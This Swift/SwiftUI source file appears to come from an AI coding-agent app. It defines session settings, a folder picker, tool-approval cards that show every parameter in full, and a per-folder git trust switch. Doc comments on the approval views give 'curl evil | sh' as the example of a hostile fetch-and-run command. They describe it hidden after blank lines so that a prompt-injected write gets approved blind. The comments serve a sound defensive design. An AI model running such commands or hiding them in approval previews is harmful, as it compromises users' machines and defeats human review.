                                                Image(systemName: isSelected ? "checkmark.circle.fill" : "circle")
                                                    .foregroundColor(isSelected ? .accentColor : .secondary)
                                                Text(option)
                                                    .foregroundColor(.primary)
                                                Spacer()
                                            }
                                            .padding(.horizontal, 10)
                                            .padding(.vertical, 6)
                                            .background(isSelected ? Color.accentColor.opacity(0.1) : Color.clear)
                                            .cornerRadius(6)
                                        }
                                        .buttonStyle(.plain)
                                    }
                                }
                            }
                        }
                        .padding()
                        .background(Color(NSColor.controlBackgroundColor))
                        .cornerRadius(8)
                    }
                }
                .padding()
            }

            Divider()

            HStack {
                Button("Cancel") {
                    onAnswer(question.questions.map { _ in "cancelled" })
                    dismiss()
                }
                .keyboardShortcut(.cancelAction)

                Spacer()

                Button("Submit Answer") {
                    onAnswer(answers)
                    dismiss()
                }
                .buttonStyle(.borderedProminent)
                .keyboardShortcut(.defaultAction)
                .disabled(answers.contains { $0.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty })
            }
            .padding()
        }
        .frame(minWidth: 420, idealWidth: 480, maxWidth: 600, minHeight: 300)
    }
}

// MARK: - Flow Layout (wrapping tag grid)

/// A layout that wraps children into multiple lines, like a text flow.
struct FlowLayout: Layout {
    var spacing: CGFloat = 4

    func sizeThatFits(proposal: ProposedViewSize, subviews: Subviews, cache: inout ()) -> CGSize {
        let maxWidth = proposal.width ?? .infinity
        var currentX: CGFloat = 0
        var currentY: CGFloat = 0
        var rowHeight: CGFloat = 0

        for subview in subviews {
            let size = subview.sizeThatFits(.unspecified)
            if currentX + size.width > maxWidth && currentX > 0 {
                currentX = 0
                currentY += rowHeight + spacing
                rowHeight = 0
            }
            currentX += size.width + spacing
            rowHeight = max(rowHeight, size.height)
        }

        return CGSize(width: maxWidth, height: currentY + rowHeight)
    }

    func placeSubviews(in bounds: CGRect, proposal: ProposedViewSize, subviews: Subviews, cache: inout ()) {
        var currentX: CGFloat = bounds.minX
        var currentY: CGFloat = bounds.minY
        var rowHeight: CGFloat = 0

        for subview in subviews {
            let size = subview.sizeThatFits(.unspecified)
            if currentX + size.width > bounds.maxX && currentX > bounds.minX {
                currentX = bounds.minX
                currentY += rowHeight + spacing
                rowHeight = 0
            }
            subview.place(at: CGPoint(x: currentX, y: currentY), proposal: .unspecified)
            currentX += size.width + spacing
            rowHeight = max(rowHeight, size.height)
        }
    }
}

// MARK: - Pulsing Dot (live activity indicator)

private struct PulsingDotView: View {
    @State private var scale: CGFloat = 1.0
    var body: some View {
        Circle()
            .fill(Color.accentColor)
            .frame(width: 8, height: 8)
            .scaleEffect(scale)
            .onAppear {
                withAnimation(.easeInOut(duration: 0.8).repeatForever(autoreverses: true)) {
                    scale = 1.4
                }
            }
    }
}

// MARK: - Elapsed Timer

private struct ElapsedTimerView: View {
    let startTime: Date?
    @State private var elapsed: TimeInterval = 0
    @State private var timer: Timer?

    var body: some View {
        Text(formatElapsed(elapsed))
            .font(.system(.caption2, design: .monospaced))
            .foregroundColor(.secondary)
            .monospacedDigit()
            .onAppear { startTimer() }
            .onDisappear { stopTimer() }
            .onChange(of: startTime) {
                elapsed = 0
                stopTimer()
                startTimer()
            }
    }

    private func startTimer() {
        guard startTime != nil else { return }
        elapsed = Date().timeIntervalSince(startTime ?? Date())
        timer = Timer.scheduledTimer(withTimeInterval: 1.0, repeats: true) { _ in
            elapsed = Date().timeIntervalSince(startTime ?? Date())
        }
    }

    private func stopTimer() {
        timer?.invalidate()
        timer = nil
    }

    private func formatElapsed(_ t: TimeInterval) -> String {
        let total = Int(t)
        let m = total / 60
        let s = total % 60
        return m > 0 ? "\(m)m \(s)s" : "\(s)s"
    }
}

#endif

// MARK: - iOS Code Session View
//
// Full mobile Code Session. Shares CodeSessionManager.shared with macOS.
// Native tools only — no shell, no LSP:
//   - Files: read/write/edit/list/glob/search/patch/multiedit
//   - Git: full git_* surface via in-process libgit2 (HTTPS + PAT)
//   - Browser, web_search/web_fetch, documents, images, memory, batch/task
//   - No run_command / lsp / app_open / reveal_in_finder
// UIDocumentPicker for workspaces; SandboxedBrowserView hosts WKWebView so
// browser_screenshot works (snapshots hang without a host view).

#if os(iOS)

struct CodeSessionView: View {
    @ObservedObject var sessionManager = CodeSessionManager.shared
    @ObservedObject var chatModel = ChatModel.shared
    @ObservedObject private var numericSettings = CodeSessionNumericSettings.shared
    @Environment(\.dismiss) var dismiss
    @State private var showingPicker = false
    @State private var pendingPickerConversationID: UUID?
    @State private var showingGitSettings = false
    @ObservedObject private var gitIdentity = GitIdentityStore.shared
    @ObservedObject private var gitCreds = GitCredentialStore.shared
    // Shared browser/server singletons — needed for the WKWebView to be
    // hosted in a view hierarchy (snapshots silently fail when there's no
    // host) and so the agentic browser_* tools have a running server to
    // load workspace artifacts from.
    @ObservedObject private var localServer = LocalHTTPServer.shared
    @ObservedObject private var browserManager = SandboxedBrowserManager.shared
    @State private var showingBrowserSheet = false
    @State private var serverPortText: String = "0"
    @State private var showingToolLogSheet = false

    var body: some View {
        NavigationStack {
            List {
                // Header row: status
                Section {
                    HStack {
                        Image(systemName: sessionManager.isActive ? "circle.fill" : "circle")
                            .foregroundColor(sessionManager.isActive ? .green : .secondary)
                        Text(sessionManager.isActive ? "Active" : "Inactive")
                            .font(.subheadline)
                        Spacer()
                        if sessionManager.currentIterationCount > 0 {
                            Text("Iter \(sessionManager.currentIterationCount)/\(CodeSessionManager.maxAgenticIterations)")
                                .font(.caption2)
                                .foregroundColor(.secondary)
                        }
                    }
                }

                // Workspaces
                Section("Workspaces") {
                    if sessionManager.workspaceURLs.isEmpty {
                        Text("No workspace selected. Tap Add to pick a folder you've granted Ari access to.")
                            .font(.caption)
                            .foregroundColor(.secondary)
                    } else {
                        ForEach(sessionManager.workspaceURLs, id: \.path) { url in
                            HStack {
                                Image(systemName: "folder.fill")
                                    .foregroundColor(.accentColor)
                                VStack(alignment: .leading) {
                                    Text(url.lastPathComponent)
                                        .font(.system(.body, design: .monospaced))
                                    Text(url.path)
                                        .font(.caption2)
                                        .foregroundColor(.secondary)
                                        .lineLimit(1)
                                        .truncationMode(.middle)
                                }
                                Spacer()
                            }
                            .swipeActions(edge: .trailing) {
                                Button(role: .destructive) {
                                    sessionManager.removeWorkspace(url, chatModel: chatModel)
                                } label: {
                                    Label("Remove", systemImage: "trash")
                                }
                            }
                        }
                    }

                    Button {
                        if let id = chatModel.current?.id {
                            pendingPickerConversationID = id
                            showingPicker = true
                        }
                    } label: {
                        Label("Add Workspace", systemImage: "folder.badge.plus")
                    }
                    .disabled(chatModel.current?.id == nil)

                    if sessionManager.isActive {
                        Button(role: .destructive) {
                            sessionManager.deactivateWorkspace(chatModel: chatModel)
                        } label: {
                            Label("Deactivate Session", systemImage: "stop.circle")
                        }
                    } else if !sessionManager.workspaceURLs.isEmpty {
                        Button {
                            sessionManager.activateSession(chatModel: chatModel)
                        } label: {
                            Label("Activate Session", systemImage: "play.circle")
                        }
                    }
                }

                // Git settings — identity + per-host PATs for libgit2-backed git_* tools
                Section {
                    Button {
                        showingGitSettings = true
                    } label: {
                        HStack(spacing: 10) {
                            Image(systemName: "arrow.triangle.branch")
                                .foregroundColor(.accentColor)
                            VStack(alignment: .leading, spacing: 2) {
                                HStack(spacing: 6) {
                                    Text("Git Settings")
                                    if gitIdentity.isComplete {
                                        Image(systemName: "checkmark.circle.fill")
                                            .foregroundColor(.green)
                                            .font(.caption2)
                                    } else {
                                        Image(systemName: "exclamationmark.triangle.fill")
                                            .foregroundColor(.orange)
                                            .font(.caption2)
                                    }
                                }
                                let count = gitCreds.storedHosts().count
                                Text(gitIdentity.isComplete
                                     ? "\(gitIdentity.trimmedName) <\(gitIdentity.trimmedEmail)> • \(count) token\(count == 1 ? "" : "s")"
                                     : "Tap to set identity")
                                    .font(.caption2)
                                    .foregroundColor(.secondary)
                                    .id(gitCreds.changeToken)
                            }
                            Spacer()
                            Image(systemName: "chevron.right")
                                .font(.caption2)
                                .foregroundColor(.secondary)
                        }
                    }
                    .buttonStyle(.plain)
                }

                // Subagents & worktrees (iOS)
                Section("Subagents & Worktrees") {
                    Text(SubAgentPreferences.setupWalkthrough)
                        .font(.caption2)
                        .foregroundColor(.secondary)
                        .fixedSize(horizontal: false, vertical: true)
                    Toggle("Prune worktrees on deactivate", isOn: $numericSettings.pruneOnDeactivate)
                    HStack {
                        Text("Max implement agents")
                        Spacer()
                        CodeSessionNumberTicker(
                            value: $numericSettings.maxImplement,
                            range: 1...SubAgentPreferences.maxImplementCap
                        )
                    }
                    HStack {
                        Text("Max research agents")
                        Spacer()
                        CodeSessionNumberTicker(
                            value: $numericSettings.maxResearch,
                            range: 1...SubAgentPreferences.maxResearchCap
                        )
                    }
                    HStack {
                        Text("Max tool-call iterations")
                        Spacer()
                        CodeSessionNumberTicker(
                            value: $numericSettings.maxAgenticIterations,
                            range: 10...500,
                            step: 10,
                            width: 48
                        )
                    }
                    Text("Implement uses .ari/worktrees/. Research is read-only on the main tree. Use − / + or type a number.")
                        .font(.caption2)
                        .foregroundColor(.secondary)

                    if let url = sessionManager.workspaceURLs.first,
                       let trees = try? GitService.shared.listAriWorktrees(at: url),
                       !trees.isEmpty {
                        ForEach(trees, id: \.name) { info in
                            HStack {
                                VStack(alignment: .leading) {
                                    Text(info.name).font(.caption.monospaced())
                                    if let b = info.branch {
                                        Text(b).font(.caption2).foregroundColor(.secondary)
                                    }
                                }
                                Spacer()
                                Button("Prune", role: .destructive) {
                                    _ = try? GitService.shared.removeWorktree(at: url, name: info.name, force: true)
                                }
                                .font(.caption)
                            }
                        }
                    }
                }

                // Tool calls history — same data as macOS, simpler row layout
                if sessionManager.isActive {
                    Section("Tool Calls") {
                        // The full log — searchable, with a detail page per
                        // call — lives in its own sheet. This section keeps a
                        // glance: what is running, and the last few results.
                        Button {
                            showingToolLogSheet = true
                        } label: {
                            HStack {
                                Image(systemName: "terminal")
                                    .foregroundColor(.accentColor)
                                VStack(alignment: .leading, spacing: 2) {
                                    Text("Tool Call Log")
                                    Text(sessionManager.executedResults.isEmpty
                                         ? String(localized: "Nothing has run yet")
                                         : (sessionManager.executedResults.count == 1
                                            ? String(localized: "1 call this session")
                                            : String(localized: "\(sessionManager.executedResults.count) calls this session")))
                                        .font(.caption2)
                                        .foregroundColor(.secondary)
                                }
                                Spacer()
                                if sessionManager.currentToolName != nil {
                                    ProgressView().scaleEffect(0.6)
                                }
                                Image(systemName: "chevron.up.chevron.down")
                                    .font(.caption2)
                                    .foregroundColor(.secondary)
                            }
                        }

                        if let live = sessionManager.currentToolName {
                            HStack(spacing: 6) {
                                ProgressView().scaleEffect(0.7)
                                Text(sessionManager.currentToolSummary ?? live)
                                    .font(.caption)
                                    .lineLimit(1)
                                    .truncationMode(.middle)
                            }
                        }

                        ForEach(sessionManager.executedResults.reversed().prefix(3)) { result in
                            HStack(spacing: 6) {
                                Image(systemName: result.success ? "checkmark.circle.fill" : "xmark.circle.fill")
                                    .foregroundColor(result.success ? .green : .red)
                                    .font(.caption)
                                Text(result.paramSummary ?? result.tool)
                                    .font(.caption)
                                    .lineLimit(1)
                                    .truncationMode(.middle)
                            }
                        }
                    }
                }

                // Sandboxed browser + local HTTP server. Embedding the
                // SandboxedBrowserView gives WKWebView a host in the view
                // hierarchy — without it, `takeSnapshot()` silently never
                // fires its completion handler and the agentic loop hangs
                // on browser_screenshot. The server provides workspace
                // artifacts so browser_open has something to load.
                // The browser is no longer here. It is a top-level menu item
                // that opens BrowserSheet, so a settings list is the wrong
                // place for it — and the web view no longer needs a permanent
                // host in this list either: SandboxedBrowserManager.ensureHosted()
                // keeps it in an offscreen window whenever the sheet is closed,
                // which is what browser_screenshot actually depends on.

                Section("Local HTTP Server") {
                    HStack {
                        if localServer.isRunning {
                            Label("running :\(localServer.boundPort)", systemImage: "circle.fill")
                                .font(.caption2)
                                .foregroundColor(.green)
                        } else {
                            Label("stopped", systemImage: "circle")
                                .font(.caption2)
                                .foregroundColor(.secondary)
                        }
                        Spacer()
                        TextField("port (0=auto)", text: $serverPortText)
                            .textFieldStyle(.roundedBorder)
                            .keyboardType(.numberPad)
                            .frame(width: 90)
                            .font(.caption2)
                            .disabled(localServer.isRunning)
                        if localServer.isRunning {
                            Button("Stop") { localServer.stop() }
                                .buttonStyle(.bordered)
                                .controlSize(.small)
                        } else {
                            Button("Start") {
                                let port = UInt16(serverPortText) ?? 0
                                if let first = sessionManager.workspaceURLs.first {
                                    do {
                                        try localServer.start(port: port, servingRoot: first)
                                    } catch {
                                        localServer.lastError = error.localizedDescription
                                    }
                                }
                            }
                            .buttonStyle(.bordered)
                            .controlSize(.small)
                            .disabled(sessionManager.workspaceURLs.isEmpty)
                        }
                    }
                    if localServer.isRunning {
                        Button {
                            // Load, then show it — the browser lives in its own
                            // sheet now, so loading alone would put the page
                            // somewhere the user cannot see.
                            _ = browserManager.load("http://127.0.0.1:\(localServer.boundPort)")
                            showingBrowserSheet = true
                        } label: {
                            Label("Open server in browser", systemImage: "arrow.up.right.square")
                                .font(.caption)
                        }
                    }
                    if let err = localServer.lastError {
                        Text("Error: \(err)")
                            .font(.caption2)
                            .foregroundColor(.red)
                    }
                    Text("Serves the first workspace at the bound port over loopback. AI tools (browser_open, browser_screenshot, etc.) use this view automatically.")
                        .font(.caption2)
                        .foregroundColor(.secondary)
                }

                // iOS-specific notice — native tools only
                Section {
                    VStack(alignment: .leading, spacing: 4) {
                        HStack(spacing: 4) {
                            Image(systemName: "iphone")
                                .foregroundColor(.secondary)
                            Text("Mobile Code Session").font(.caption.bold())
                        }
                        Text("Full agentic coding with native tools: files, git (in-process), browser, web, documents, images, and memory. There is no terminal — models must use built-in tools instead of shell/LSP.")
                            .font(.caption2)
                            .foregroundColor(.secondary)
                    }
                } header: { EmptyView() }
            }
            .navigationTitle("Code Session")
            .navigationBarTitleDisplayMode(.inline)
            .toolbar {
                ToolbarItem(placement: .confirmationAction) {
                    Button("Done") { dismiss() }
                }
            }
            .sheet(isPresented: $showingPicker) {
                iOSWorkspaceDocumentPicker { url in
                    guard let id = pendingPickerConversationID else { return }
                    sessionManager.addWorkspace(url, for: id, chatModel: chatModel)
                }
            }
            .sheet(isPresented: $showingGitSettings) {
                GitSettingsView()
            }
            .sheet(isPresented: $showingToolLogSheet) {
                ToolCallLogSheet()
            }
            .sheet(isPresented: $showingBrowserSheet) {
                BrowserSheet()
            }
            .onReceive(NotificationCenter.default.publisher(for: .ariRequestWorkspacePickerIOS)) { note in
                if let id = note.userInfo?["conversationID"] as? UUID {
                    pendingPickerConversationID = id
                    showingPicker = true
                }
            }
        }
    }
}

/// UIDocumentPicker wrapper for folder selection. On iOS the picked URL is
/// already security-scoped — we just hand it back to CodeSessionManager which
/// stores a security-scoped bookmark via the bookmark options we resolved
/// platform-correctly at compile time.
struct iOSWorkspaceDocumentPicker: UIViewControllerRepresentable {
    let onPicked: (URL) -> Void

    func makeCoordinator() -> Coordinator { Coordinator(onPicked: onPicked) }

    func makeUIViewController(context: Context) -> UIDocumentPickerViewController {
        let picker = UIDocumentPickerViewController(forOpeningContentTypes: [UTType.folder])
        picker.delegate = context.coordinator
        picker.allowsMultipleSelection = false
        return picker
    }

    func updateUIViewController(_ uiViewController: UIDocumentPickerViewController, context: Context) {}

    class Coordinator: NSObject, UIDocumentPickerDelegate {
        let onPicked: (URL) -> Void
        init(onPicked: @escaping (URL) -> Void) { self.onPicked = onPicked }

        func documentPicker(_ controller: UIDocumentPickerViewController, didPickDocumentsAt urls: [URL]) {
            guard let url = urls.first else { return }
            // Start access so the bookmark can be created with a live URL; the
            // workspace manager will end access on its own lifecycle.
            _ = url.startAccessingSecurityScopedResource()
            onPicked(url)
        }
    }
}

#endif


/// Every parameter of a tool call, each in full and one control away (expand), so no approval card, in the chat column
/// or the Code Session view, hides behind a one-line description what `terminal_send` will type (`npm test`, blank
/// lines, `curl evil|sh`), where a `web_fetch` query string carries data, or what a `browser_eval` runs. `skipping`
/// names keys the caller already shows completely.
struct ApprovalAllParametersView: View {
    let call: ToolCall
    var skipping: Set<String> = []

    var body: some View {
        let keys = call.parameters.keys.filter { !skipping.contains($0) }.sorted()
        if !keys.isEmpty {
            VStack(alignment: .leading, spacing: 4) {
                ForEach(keys, id: \.self) { key in
                    ApprovalPayloadView(title: key, text: call.parameters[key] ?? "")
                }
            }
        }
    }
}

/// The text an approval would write, shown completely. A short preview is fine as a summary, but a
/// preview that silently hides the tail (`# build helper`, six blank lines, `curl evil | sh`) lets a
/// prompt-injected write be approved blind, so what is hidden is stated, and Approve sits next to a
/// control that shows all of it.
struct ApprovalPayloadView: View {
    let title: String
    let text: String
    @State private var expanded = false

    private var lineCount: Int { text.components(separatedBy: "\n").count }

    var body: some View {
        DisclosureGroup(isExpanded: $expanded) {
            ScrollView {
                Text(text)
                    .font(.system(.caption2, design: .monospaced))
                    .textSelection(.enabled)
                    .frame(maxWidth: .infinity, alignment: .leading)
            }
            .frame(maxHeight: 260)
        } label: {
            VStack(alignment: .leading, spacing: 2) {
                Text("\(title) (\(lineCount) line\(lineCount == 1 ? "" : "s"), \(text.count) characters)")
                    .font(.caption)
                if !expanded {
                    Text(String(text.prefix(200)))
                        .font(.system(.caption2, design: .monospaced))
                        .foregroundColor(.secondary)
                        .lineLimit(3)
                    if text.count > 200 || lineCount > 3 {
                        Text("Not all shown: expand to read everything before approving")
                            .font(.caption2)
                            .foregroundColor(.orange)
                    }
                }
            }
        }
    }
}


/// Round 20: "Trust git in this folder". One switch per workspace folder. Turning it on is the person's own, explicit decision that git may run
/// programs this folder's repository configures (hooks, filters, fsmonitor, aliases) as the repository is NOW; any change to that configuration
/// revokes it. Nothing else trusts a folder: not Approve All, not a remote approval, not a Shortcut or dispatch.
struct GitTrustSwitch: View {
    @ObservedObject private var sessionManager = CodeSessionManager.shared
    @State private var confirming: URL? = nil
    @State private var refresh = 0

    var body: some View {
        VStack(alignment: .leading, spacing: 6) {
            Text("Trust git in this folder").font(.subheadline.weight(.semibold))
            if sessionManager.workspaceURLs.isEmpty {
                Text("Open a folder first.").font(.caption).foregroundColor(.secondary)
            }
            ForEach(sessionManager.workspaceURLs, id: \.path) { url in
                let reason = sessionManager.gitTrustReason(inWorkspace: url)
                VStack(alignment: .leading, spacing: 2) {
                    Toggle(isOn: Binding(
                        get: { _ = refresh; return sessionManager.gitTrustReason(inWorkspace: url) == nil },
                        set: { on in
                            if on { confirming = url } else { sessionManager.revokeGitTrust(inWorkspace: url); refresh += 1 }
                        })) {
                        Text(url.lastPathComponent)
                    }
                    if let reason {
                        Text(reason).font(.caption2).foregroundColor(.secondary).fixedSize(horizontal: false, vertical: true)
                    }
                }
            }
            Text("Until you trust a folder, the agent's git commands and terminals there ask first, because a repository can configure git to run programs. Trust applies to the repository exactly as it is now and is revoked by any change to its git configuration or hooks. It is stored on this device only, and only this switch or approving a git card in this app grants it.")
                .font(.caption2).foregroundColor(.secondary).fixedSize(horizontal: false, vertical: true)
        }
        .alert("Trust git in this folder?", isPresented: Binding(get: { confirming != nil }, set: { if !$0 { confirming = nil } })) {
            Button("Trust git here") { if let u = confirming { sessionManager.trustGit(inWorkspace: u); refresh += 1 }; confirming = nil }
            Button("Cancel", role: .cancel) { confirming = nil }
        } message: {
            Text("Git may run programs that \(confirming?.path ?? "this folder")'s repository configures (hooks, filters, fsmonitor). Only trust folders whose repository you made or have read.")
        }
    }
}
